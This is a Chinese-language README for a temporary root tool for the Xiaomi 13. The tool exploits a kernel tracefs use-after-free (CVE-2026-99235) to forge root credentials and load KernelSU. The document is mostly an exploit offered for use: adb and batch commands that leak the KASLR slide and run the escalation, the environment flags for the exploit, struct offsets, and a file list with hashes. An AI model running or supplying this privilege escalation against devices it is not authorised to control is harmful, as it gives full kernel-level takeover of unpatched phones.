# 小米 13 (fuxi) 5.15.167 临时 root

**简体中文** | [English](README_en.md)

小米 13（`fuxi`，高通 SM8550 / kalama）、**HyperOS 2 / OS2.0.215.0.VMCCNXM** 的一次性 root 工具。
免解锁 BL、不刷机、不改分区；**临时 root，重启失效**。

| 项目 | 说明 |
|---|---|
| 内核 | `5.15.167-android13-8-00014-gbf0a81a7f319-ab13297889` |
| 系统 | OS2.0.215.0.VMCCNXM（Android 15，AQ3A.240912.001） |
| 漏洞 | **CVE-2026-99235**（tracefs hist `field_var` UAF → static_call 8 字节写） |
| 效果 | fake cred `uid=0` + 全 caps；装载 KernelSU LKM（`kernelsu-332.ko`）→ `/system/bin/su` |
| 状态 | **已实机验证**（2026-12-30，Xiaomi 13 / OS2.0.215.0 / KernelSU：`ksu: done uid=0`、`kernelsu ... Live`、insmod rc=0） |

> 漏洞仍在：CVE-2026-99235 上游修复在 5.15.224，本机 5.15.167 未修。BTF 里
> `field_var_hist` 仍是未修布局 `{hist_data, cmd}` 16 字节；关键偏移与 5.15.197 移植版一致
> （`hist_trigger_data` 0x7e8、`task_struct.real_cred/cred` 0x790/0x798、`cred` 0xb0、
> `tracepoint.funcs` 0x40 等）。详见 `USAGE_zh.md` / `USAGE_en.md`。

## 用法（Windows）

1. 手机开「开发者选项 → USB 调试」，USB 连电脑并授权。
2. 电脑有 adb（PATH 里，或把 `adb.exe` 放本目录）。
3. 双击 **`xiaomi13_root.bat`**：
   - 第 1 步 `mkprofile auto` 泄漏 KASLR slide（生成 `/data/local/tmp/xiaomi13.runtime`）
   - 第 2 步 `run` 跑 exploit → uid 0 → 装 `kernelsu-332.ko` → `/data/adb/ksud`
   - 看到 `ksu: done uid=0 euid=0 fsuid=0 ...` 即成功（进程会 park 住，属正常）
   - 脚本会实时显示日志；内核不匹配会中止
4. 验证：
   ```bat
   adb shell /system/bin/su -c id
   ```
   su 没反应/未授权：打开手机 KernelSU → 设置 → 打开 **SuCompat**，再试。
   管理器没装时：`adb shell /system/bin/su -c "pm install -r /data/local/tmp/ksu.apk"`

失败、卡住或重启后想抓现场：双击 **`xiaomi13_getlog.bat`**（只读）或 **`xiaomi13_diag.bat`**，
把 `xiaomi13_diag` 文件夹发出来。

## 命令行

```bash
adb push mi_xiaomi13_root xiaomi13.profile kernelsu-332.ko ksud ksu.apk /data/local/tmp/
adb shell chmod 755 /data/local/tmp/mi_xiaomi13_root /data/local/tmp/ksud
adb shell chmod 644 /data/local/tmp/xiaomi13.profile /data/local/tmp/kernelsu-332.ko /data/local/tmp/ksu.apk

# 1) 每次开机都要重新泄漏 slide（KASLR 每次开机变）
adb shell 'cd /data/local/tmp && \
  EK_SCHEME=cve-2026-99235 EK_PROFILE=/data/local/tmp/xiaomi13.profile \
  EK_RUNTIME=/data/local/tmp/xiaomi13.runtime \
  ./mi_xiaomi13_root mkprofile auto'

# 2) 提权
adb shell 'cd /data/local/tmp && \
  EK_SCHEME=cve-2026-99235 EK_PROFILE=/data/local/tmp/xiaomi13.profile \
  EK_RUNTIME=/data/local/tmp/xiaomi13.runtime \
  EK_UID0=1 EK_NOGATE=1 EK_FAST=1 \
  EK_KO=/data/local/tmp/kernelsu-332.ko EK_KSUD_SRC=/data/local/tmp/ksud \
  EK_MGR=me.weishu.kernelsu \
  ./mi_xiaomi13_root run'
```

成功后进程会 park 住（占着 fake cred 页），**不要 kill**；重启是唯一清理方式。

## 文件

| 文件 | 说明 |
|---|---|
| `mi_xiaomi13_root` | exploit 引擎（juzi-spin，aarch64 静态，CVE-2026-99235） |
| `xiaomi13.profile` | 本机 profile（bootsym 从本机 boot.img 推：8 符号 + 14 锚点 + 6 L2 + 286 导入符号） |
| `kernelsu-332.ko` | KernelSU 3.3.2 内核模块（GKI android13-5.15，按本机 vermagic + 符号重链接） |
| `ksud` / `ksu.apk` | KernelSU 用户态 / 管理器 APK（v3.3.1） |
| `xiaomi13_root.bat` | Windows 一键提权 |
| `xiaomi13_diag.bat` | 诊断（只跑安全 `mkprofile auto`，不触发 UAF） |
| `xiaomi13_getlog.bat` | 只读抓现场（不触发漏洞，卡住时用） |
| `src/` | 引擎源码 + `bootsym` 生成器（来自 redmi15 仓库同一套 99235 引擎） |

md5：

```
acc3ecde16b5c49f502410b18afe7ac5  mi_xiaomi13_root
1ffdb2c85aac3954912fc7dffe4ae388  xiaomi13.profile
28832c5aafdfaeb0beae240d1c80b3ff  kernelsu-332.ko
b7b87ee9dc0e57a393a28d88055e06fa  ksud
c8d438ea5948522bfb5911da6ff3d91e  ksu.apk
```

## 来源 / 许可

- exploit 引擎：[wmdhs12138/CVE-2026-99235-vivo-5.15.197](https://github.com/wmdhs12138/CVE-2026-99235-vivo-5.15.197)（MPL-2.0）
- KernelSU 用户态 / 模块 / 管理器：`tiann/KernelSU` v3.3.1 / 3.3.2（GPL-3.0）
- `xiaomi13.profile` 由 `src/helpers/bootsym.c` 从本机 `boot.img` 生成
- 详见 `NOTICE.md` / `LICENSE`
